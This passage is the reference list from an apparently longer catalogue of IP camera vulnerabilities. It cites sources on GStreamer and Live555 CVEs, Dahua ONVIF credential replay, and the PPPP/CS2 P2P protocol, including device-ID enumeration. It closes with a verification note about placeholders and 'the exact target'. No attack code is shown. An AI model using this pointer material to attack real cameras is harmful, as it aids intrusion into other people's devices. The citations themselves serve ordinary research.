- CVE-2026-125712 (GStreamer RTCP SDES out-of-bounds read): https://access.redhat.com/security/cve/CVE-2026-125712
- CVE-2018-4013 (legacy Live555 RTSP-over-HTTP header overflow) — one-line context: https://nvd.nist.gov/vuln/detail/CVE-2018-4013

ONVIF and the Dahua credential-replay class:

- Nozomi Networks — vulnerability in Dahua's ONVIF implementation: https://nozominetworks.com/blog/vulnerability-in-dahua-s-onvif-implementation-threatens-ip-camera-security

PPPP / CS2 P2P camera stack:

- palant.info — An overview of the PPPP protocol for IoT cameras (2025-11-05; UDP/32108 LAN broadcast vs UDP/32100 rendezvous, CS2 22-letter verifier, prefix map, protocol variants): https://palant.info/2025/11/05/an-overview-of-the-pppp-protocol-for-iot-cameras/
- Paul Marrapese — hacked.camera (device-ID enumeration, CVE-2019-11219/-11220): https://hacked.camera/
- CVE-2020-9525 / CVE-2020-9526 (CS2 Network P2P MITM / information exposure) — one-line context: https://nvd.nist.gov/vuln/detail/CVE-2020-9525

*Verification note (2026-12-02): CVE identifiers, affected components, and fix/impact framing were checked against NVD, Tenable, SentinelOne, Rapid7, Red Hat, and the GStreamer security center as cited. Camera CVEs are highly model- and firmware-specific — confirm the exact target against the primary advisory before relying on a row. Where sources disagreed on attack vector (e.g. CVE-2026-12527 local-vs-network), the discrepancy is noted rather than resolved. All request/command examples use `TARGET_IP`/`ATTACKER_IP`/`198.51.100.0/24` placeholders; vendor path strings and protocol constants are factual.*
